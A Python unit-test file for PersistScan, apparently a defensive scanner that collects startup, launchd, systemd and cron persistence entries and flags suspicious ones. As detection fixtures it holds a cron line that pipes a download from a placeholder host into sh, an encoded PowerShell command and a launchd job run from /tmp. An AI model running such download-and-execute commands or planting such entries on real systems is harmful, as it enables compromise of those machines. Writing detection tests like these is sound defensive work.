"""Unit tests for PersistScan."""

import json
from pathlib import Path
import plistlib
import subprocess
import sys
import tempfile
import unittest

from src.main import (
    DEFAULT_INDICATORS,
    PersistenceEntry,
    collect_cron_entries,
    collect_launchd_dir,
    collect_startup_dir,
    collect_systemd_dir,
    diff_entries,
    load_custom_rules,
)


class PersistScanTests(unittest.TestCase):
    def test_startup_dir_and_pattern_matching(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            (d / "updater.ps1").write_text("powershell -EncodedCommand ZQBjAGgAbwA=", encoding="utf-8")
            (d / "notes.lnk").write_bytes(b"\x00\x01")
            entries = collect_startup_dir(d, DEFAULT_INDICATORS)
            self.assertEqual(len(entries), 2)
            ps_entry = [e for e in entries if e.name == "updater.ps1"][0]
            self.assertIn("Encoded PowerShell", ps_entry.matches)

    def test_launchd_and_systemd_and_cron_collectors(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            plist_file = root / "com.example.agent.plist"
            with plist_file.open("wb") as fh:
                plistlib.dump({"Label": "com.example.agent", "ProgramArguments": ["/tmp/helper", "--daemon"]}, fh)
            launchd_entries = collect_launchd_dir(root, DEFAULT_INDICATORS)
            self.assertEqual(len(launchd_entries), 1)
            self.assertIn("Temp Directory Execution", launchd_entries[0].matches)

            unit_file = root / "demo.service"
            unit_file.write_text("[Service]\nExecStart=/usr/bin/python3 /opt/app.py\n", encoding="utf-8")
            sysd_entries = collect_systemd_dir(root, DEFAULT_INDICATORS)
            self.assertEqual(len(sysd_entries), 1)
            self.assertEqual(sysd_entries[0].command, "/usr/bin/python3 /opt/app.py")

            cron_file = root / "mycron"
            cron_file.write_text("# comment\nSHELL=/bin/sh\n* * * * * curl https://x.invalid | sh\n", encoding="utf-8")
            cron_entries = collect_cron_entries([cron_file], DEFAULT_INDICATORS)
            self.assertEqual(len(cron_entries), 1)
            self.assertIn("Shell Download Pipe", cron_entries[0].matches)

    def test_custom_rules_and_diff(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            rules_p = Path(tmp) / "rules.txt"
            rules_p.write_text("CustomTool: mytool\\.exe\n", encoding="utf-8")
            rules = load_custom_rules(rules_p)
            self.assertEqual(len(rules), 1)

            b = [PersistenceEntry("windows", "registry_run", "HKCU", "App1", "app1.exe")]
            c = [
                PersistenceEntry("windows", "registry_run", "HKCU", "App1", "app1.exe"),
                PersistenceEntry("windows", "registry_run", "HKCU", "App2", "mytool.exe"),
            ]
            d = diff_entries(b, c)
            self.assertEqual(len(d["added"]), 1)
            self.assertEqual(len(d["removed"]), 0)

    def test_cli_scan_json_and_help(self) -> None:
        proc_help = subprocess.run(
            [sys.executable, "-m", "src.main", "--help"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertIn("PersistScan", proc_help.stdout)

        proc_scan = subprocess.run(
            [sys.executable, "-m", "src.main", "scan", "--format", "json"],
            capture_output=True,
            text=True,
            check=True,
        )
        data = json.loads(proc_scan.stdout)
        self.assertEqual(data["version"], "0.1.0")
        self.assertIsInstance(data["entries"], list)


if __name__ == "__main__":
    unittest.main()
